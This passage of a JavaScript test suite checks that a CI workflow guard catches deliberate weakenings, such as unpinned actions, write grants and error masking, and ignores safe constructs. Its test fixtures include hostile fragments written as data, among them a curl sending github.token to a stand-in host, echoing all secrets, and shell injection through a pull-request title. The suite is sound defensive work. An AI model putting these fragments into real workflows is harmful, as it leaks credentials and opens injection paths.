  assert.ok(!normalizedLfSafe.includes('\r\n'), 'the LF mutation fixture must contain only LF line endings');
  assert.equal(
    normalizedCrlfSafe.replace(/\r\n/g, '\n'),
    normalizedLfSafe,
    'the CRLF mutation fixture must be the same ShellCheck block with normalized CRLF line endings'
  );

  const omittedFromLf = removeExpectedShellcheckScriptEntry(normalizedLfSafe, omittedScript);
  const omittedFromCrlf = removeExpectedShellcheckScriptEntry(normalizedCrlfSafe, omittedScript);
  assert.notEqual(omittedFromLf, normalizedLfSafe, 'the LF mutation must alter the safe fixture');
  assert.notEqual(omittedFromCrlf, normalizedCrlfSafe, 'the CRLF mutation must alter the safe fixture');
  assert.ok(
    shellcheckGateViolations(omittedFromLf).includes('script-list'),
    'the real ShellCheck detector must reject the LF script-list mutation'
  );
  assert.ok(
    shellcheckGateViolations(omittedFromCrlf).includes('script-list'),
    'the real ShellCheck detector must reject the CRLF script-list mutation'
  );

  assert.throws(
    () => removeExpectedShellcheckScriptEntry(normalizedLfSafe, 'tools/deploy/not-present.sh'),
    /expected exactly one complete quoted array-entry line/,
    'a missing expected-script entry must be rejected'
  );
  const duplicateEntryFixture = normalizedLfSafe.replace(exactLfEntry, exactLfEntry + exactLfEntry);
  assert.notEqual(duplicateEntryFixture, normalizedLfSafe, 'the duplicate-entry fixture must be synthetic');
  assert.throws(
    () => removeExpectedShellcheckScriptEntry(duplicateEntryFixture, omittedScript),
    /expected exactly one complete quoted array-entry line/,
    'duplicate expected-script entries must be rejected'
  );
  const similarlyNamedFixture = normalizedLfSafe.replace(
    exactLfEntry,
    similarlyNamedLfEntry + exactLfEntry
  );
  const similarlyNamedMutation = removeExpectedShellcheckScriptEntry(similarlyNamedFixture, omittedScript);
  assert.ok(
    similarlyNamedMutation.includes(similarlyNamedLfEntry),
    'a similarly named script entry must remain untouched'
  );

  const mutations = [
    ['floating or wrong version', safe.replace("shellcheck_version='0.11.0'", "shellcheck_version='latest'"), 'version-pin'],
    ['wrong checksum', safe.replace(SHELLCHECK_SHA256, '0'.repeat(64)), 'checksum'],
    ['checksum after extraction', safe.replace('sha256sum --check --strict',
      'tar -xJf "$archive" -C "$work_dir"; sha256sum --check --strict'), 'verification-order'],
    ['HTTPS redirect restriction removed', safe.replace("--proto-redir '=https'", '--proto-redir =all'), 'https-only-download'],
    ['rendered Mac installer syntax check removed', safe.replace('bash -n "$rendered_mac_installer"', 'true'), 'rendered-mac-installer'],
    ['tracked shell-script syntax check removed', safe.replace('bash -n "$script"', 'true'), 'script-syntax'],
    ['one script omitted from normalized LF', omittedFromLf, 'script-list'],
    ['one script omitted from normalized CRLF', omittedFromCrlf, 'script-list'],
    ['git parity check removed', safe.replace('git ls-files -z', 'printf'), 'tracked-list-parity'],
    ['tracked count comparison weakened', safe.replace(
      'if [ "${#tracked_scripts[@]}" -ne "${#expected_scripts[@]}" ]; then',
      'if [ "${#tracked_scripts[@]}" -eq "${#expected_scripts[@]}" ]; then'), 'tracked-list-parity'],
    ['lint exit masked', safe.replace('"${expected_scripts[@]}"', '"${expected_scripts[@]}" || true'), 'lint-masking'],
    ['severity downgraded', safe.replace('env -u SHELLCHECK_OPTS', 'env -u SHELLCHECK_OPTS --severity=error'), 'lint-masking'],
    ['deployment script executed', safe.replace('env -u SHELLCHECK_OPTS',
      'bash tools/deploy/run_remote.sh\n          env -u SHELLCHECK_OPTS'), 'deployment-capability'],
    ['deployment script executed directly', safe.replace('env -u SHELLCHECK_OPTS',
      './tools/deploy/remote_apply.sh\n          env -u SHELLCHECK_OPTS'), 'deployment-capability'],
    ['recursive cleanup introduced', safe.replace('env -u SHELLCHECK_OPTS',
      'rm -rf "$work_dir"\n          env -u SHELLCHECK_OPTS'), 'ephemeral-temp'],
  ];

  const missed = mutations
    .filter(([, candidate, expected]) => !shellcheckGateViolations(candidate).includes(expected))
    .map(([name, , expected]) => `${name} (expected ${expected})`);
  assert.deepEqual(
    missed,
    [],
    'The ShellCheck guard failed to catch these deliberate weakenings:\n  ' + missed.join('\n  ')
  );
});

test('no untrusted pull-request text is interpolated anywhere', () => {
  const hits = UNTRUSTED_CONTEXTS.filter((d) => d.re.test(CODE)).map((d) => d.name);
  assert.deepEqual(
    hits, [],
    'Untrusted context interpolated: ' + hits.join(', ') + '\n' +
      'A PR title/body/branch name is attacker-authored. Interpolated into a `run:` block it is shell\n' +
      'injection with the runner\'s privileges. If such a value is ever genuinely needed, pass it through\n' +
      '`env:` and quote it — never inline it into the script body.'
  );
});

/* ── 20. GUARD SELF-TESTS ───────────────────────────────────────────────────────────────────────
 *
 * A guard nobody has attacked is a guess. These run every fragment through the ACTUAL detectors (not a
 * copy of them), so they prove the real guard's behaviour — a fragment "caught" here would fail one of
 * the real tests above. They cover the security-review evasions (F1, F2, F4, F5, F6) directly, in every
 * surface form, and confirm the guard stays quiet on the safe constructs this workflow itself uses.
 * ─────────────────────────────────────────────────────────────────────────────────────────────── */

/** Run a YAML fragment through the real detectors. Returns the list of properties that fired. */
function realDetectors(yaml) {
  const code = stripComments(yaml);
  const active = activeLines(yaml).join('\n');
  const triggers = extractTriggers(code) || new Set();
  const out = [];
  if ([...triggers].some((t) => BANNED_TRIGGERS.includes(t))) out.push('banned-trigger');
  if (writeGrants(code).length) out.push('write-grant');
  if (SECRET_CONTEXTS.some((s) => s.re.test(code))) out.push('secret-exposure');
  if (/self-hosted/i.test(code)) out.push('self-hosted');
  const uses = [...code.matchAll(/uses:\s*([^\s]+)/g)].map((m) => m[1]);
  if (uses.length && uses.some((u) => !/@[0-9a-f]{40}$/.test(u))) out.push('unpinned-action');
  if (ALL_COMMANDS.some((d) => d.re.test(active))) out.push('dangerous-command');
  if (INFRA_REFS.some((d) => d.re.test(active))) out.push('infra-ref');
  if (UNTRUSTED_CONTEXTS.some((d) => d.re.test(code))) out.push('untrusted-context');
  if (/^\s*environment:\s*\S/m.test(code)) out.push('environment');
  if (/^\s*services:\s*$/m.test(code)) out.push('service');
  if (/continue-on-error/i.test(code) || /\|\|\s*true\b/.test(active) || /set\s+\+e\b/.test(active) ||
      PS_ERROR_SUPPRESSION.some((p) => p.re.test(active))) out.push('error-swallow');
  return out;
}

test('guard self-test: dangerous fragments are caught however they are written', () => {
  const MUST_CATCH = [
    // ── F1: banned triggers in every surface form ──
    ['pull_request_target block-style', 'on:\n  pull_request_target:\n  push:\n'],
    ['pull_request_target with a value', 'on:\n\n  pull_request_target:\n    types:\n      - opened\n'],
    ['double-quoted "pull_request_target"', 'on:\n  pull_request:\n  "pull_request_target":\n    types: [opened]\n  push:\n  workflow_dispatch:\n'],
    ["single-quoted 'pull_request_target'", "on:\n  pull_request:\n  'pull_request_target': {}\n  push:\n  workflow_dispatch:\n"],
    ['flow-style pull_request_target', 'on: {pull_request: {}, pull_request_target: {types: [opened]}}\n'],
    ['quoted schedule', 'on:\n  pull_request:\n  "schedule":\n    - cron: "0 0 * * *"\n'],
    ['flow-style workflow_run', 'on: {workflow_run: {workflows: [x]}}\n'],
    // ── F2: write grants in every surface form ──
    ['top-level permissions: write-all', 'permissions: write-all\n'],
    ['job-level permissions: write-all', 'jobs:\n  evil:\n    runs-on: ubuntu-24.04\n    permissions: write-all\n'],
    ['flow-style {contents: write}', 'permissions: {contents: write}\n'],
    ['quoted "id-token": "write"', 'permissions:\n  "id-token": "write"\n'],
    ['job-level packages: write', 'jobs:\n  x:\n    permissions:\n      packages: write\n'],
    ['permissions: read-all', 'permissions: read-all\n'],
    // ── F4: secret / token exposure ──
    ['github.token in env', 'jobs:\n  x:\n    steps:\n      - run: echo "$T"\n        env:\n          T: ${{ github.token }}\n'],
    ['github.token in a curl', 'jobs:\n  x:\n    steps:\n      - run: curl "https://example.invalid/?token=${{ github.token }}"\n'],
    ['toJSON(secrets)', 'jobs:\n  x:\n    steps:\n      - run: echo ${{ toJSON(secrets) }}\n'],
    ["secrets['NAME'] bracket form", "jobs:\n  x:\n    steps:\n      - run: echo ${{ secrets['DEPLOY'] }}\n"],
    ["github['token'] bracket form", "jobs:\n  x:\n    steps:\n      - run: echo ${{ github['token'] }}\n"],
    ['secrets.NAME dotted, odd spacing', 'env:\n  T: ${{     secrets.MY_TOKEN }}\n'],
    // ── F5: PowerShell failure suppression ──
    ["$ErrorActionPreference = 'SilentlyContinue'", "jobs:\n  x:\n    steps:\n      - shell: pwsh\n        run: $ErrorActionPreference = 'SilentlyContinue'; dotnet build\n"],
    ['$ErrorActionPreference = "Continue"', 'jobs:\n  x:\n    steps:\n      - run: $ErrorActionPreference = "Continue"\n'],
    ['-ErrorAction SilentlyContinue', 'jobs:\n  x:\n    steps:\n      - run: dotnet build -ErrorAction SilentlyContinue\n'],
    ['-ea Continue', 'jobs:\n  x:\n    steps:\n      - run: Do-Thing -ea Continue\n'],
    // ── F6: gh api mutations ──
    ['gh api -X POST', 'jobs:\n  x:\n    steps:\n      - run: gh api -X POST repos/o/r/issues\n'],
    ['gh api --method DELETE', 'jobs:\n  x:\n    steps:\n      - run: gh api --method DELETE repos/o/r/x\n'],
    // ── original coverage retained ──
    ['self-hosted (list form)', 'jobs:\n  x:\n    runs-on: [self-hosted, linux]\n'],
    ['unpinned action @v4', '    steps:\n      - uses: actions/checkout@v4\n'],
    ['action pinned to a branch', '    steps:\n      - uses: some/action@main\n'],
    ['continue-on-error', '    steps:\n      - run: npm test\n        continue-on-error: true\n'],
    ['|| true', '    steps:\n      - run: npm test || true\n'],
    ['rsync hidden behind an inline #', '    steps:\n      - run: echo "#"; rsync -az ./ user@host:/var/www\n'],
    ['ssh deploy across lines', '    steps:\n      - run: |\n          set -e\n          ssh deploy@host "systemctl restart milepost"\n'],
    ['MSI build', '    steps:\n      - run: ./agent/build-templates.ps1\n'],
    ['artifact upload action', '    steps:\n      - uses: actions/upload-artifact@aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa\n'],
    ['production host', '    steps:\n      - run: curl https://support.8westit.com/api/health\n'],
    ['Mission Control IP', '    steps:\n      - run: nc -z 45.33.125.99 443\n'],
    ['database service', '    services:\n      db:\n        image: mysql:8\n'],
    ['shell injection via PR title', '    steps:\n      - run: echo "${{ github.event.pull_request.title }}"\n'],
    ['shell injection via head_ref', '    steps:\n      - run: git checkout ${{ github.head_ref }}\n'],
    ['protected environment', '  deploy:\n    environment: production\n'],
  ];

  const missed = MUST_CATCH.filter(([, yaml]) => realDetectors(yaml).length === 0).map(([n]) => n);
  assert.deepEqual(
    missed, [],
    'The CI guard FAILED to catch these dangerous fragments, so the workflow could be weakened without any\n' +
      'test failing:\n  ' + missed.join('\n  ')
  );
});

test('guard self-test: safe constructs are not falsely flagged', () => {
  const MUST_IGNORE = [
    // The real workflow's own comments name every banned thing. If these tripped the guard it would be
    // unusable and someone would delete it — the exact failure it exists to prevent.
    ['comment: why pull_request_target is banned', '# pull_request_target: is BANNED because it exposes secrets to forks.\non:\n  pull_request:\n  push:\n  workflow_dispatch:\n'],
    ['comment: mentioning secrets', '# Never reference ${{ secrets.ANYTHING }} or ${{ github.token }} here.\npermissions:\n  contents: read\n'],
    ['comment: mentioning self-hosted', '# A self-hosted runner would run untrusted PR code on our hardware.\njobs:\n  x:\n    runs-on: ubuntu-24.04\n'],
    ['comment: ssh / rsync / gh api', '# This workflow performs no ssh, scp, rsync, or gh api writes.\n    steps:\n      - run: npm test\n'],
    ['comment: naming the production host', '# CI never contacts support.8westit.com.\n    steps:\n      - run: npm test\n'],
    ['release-tag comment beside a SHA pin', '    steps:\n      - uses: actions/checkout@9c091bb21b7c1c1d1991bb908d89e4e9dddfe3e0 # v7.0.0\n'],
    ['read-only top-level permissions', 'permissions:\n  contents: read\n'],
    ['quoted "contents": "read"', 'permissions:\n  "contents": "read"\n'],
    ['empty permissions map on the gate job', '  ci-gate:\n    permissions: {}\n'],
    ['read-only gh api (no mutating verb)', '    steps:\n      - run: gh api repos/o/r --jq .default_branch\n'],
    ["approved $ErrorActionPreference = 'Stop'", "    steps:\n      - run: $ErrorActionPreference = 'Stop'; dotnet build\n"],
    ['echo containing the word deployment', '    steps:\n      - run: echo "green CI does not authorize deployment"\n'],
    ['github.ref in a concurrency group', 'concurrency:\n  group: ${{ github.workflow }}-${{ github.ref }}\n'],
    // Approved triggers in quoted / flow form must NOT fire the banned-trigger detector.
    ['quoted approved triggers', 'on:\n  "pull_request":\n  "push":\n    branches: [main]\n  "workflow_dispatch":\n'],
    ['flow-style approved triggers', 'on: {pull_request: {}, push: {branches: [main]}, workflow_dispatch: {}}\n'],
  ];

  const falsePositives = MUST_IGNORE
    .filter(([, yaml]) => realDetectors(yaml).length > 0)
    .map(([n, yaml]) => `${n} -> fired: ${realDetectors(yaml).join(', ')}`);
  assert.deepEqual(
    falsePositives, [],
    'The CI guard flagged safe constructs. False positives get guards deleted:\n  ' + falsePositives.join('\n  ')
  );
});

test('guard self-test: extractTriggers reads quoted and flow-style approved sets correctly', () => {
  const expected = ['pull_request', 'push', 'workflow_dispatch'].sort();
  const forms = {
    'block, unquoted': 'on:\n  pull_request:\n  push:\n    branches: [main]\n  workflow_dispatch:\n',
    'block, double-quoted keys': 'on:\n  "pull_request":\n  "push":\n  "workflow_dispatch":\n',
    "block, single-quoted keys": "on:\n  'pull_request':\n  'push':\n  'workflow_dispatch':\n",
    'flow mapping': 'on: {pull_request: {}, push: {branches: [main]}, workflow_dispatch: {}}\n',
  };
  for (const [label, yaml] of Object.entries(forms)) {
    const got = [...(extractTriggers(yaml) || new Set())].sort();
    assert.deepEqual(got, expected, `extractTriggers misread the ${label} form: ${JSON.stringify(got)}`);
  }
});
